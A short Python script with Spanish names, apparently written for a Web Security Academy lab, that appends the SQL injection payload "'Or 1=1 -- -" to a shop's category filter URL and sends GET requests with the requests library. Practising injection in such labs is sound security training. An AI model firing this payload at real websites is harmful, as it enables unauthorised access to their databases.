import requests

class Peticiones:

    def __init__(self):

        self.url="https://0ae0007103c391578354824800d60056.web-security-academy.net/filter?category=Lifestyle"
        self.payload="'Or 1=1 -- -"
        self.url_completa =self.url+self.payload

    def realizarPeticion(self,url):


        try:
            respuesta = requests.get(url)
            respuesta.raise_for_status()
            return respuesta.text

        except requests.exceptions.RequestException as e:
            print(f"Ocurrio un error al enviar la peticion a {url} : {e}")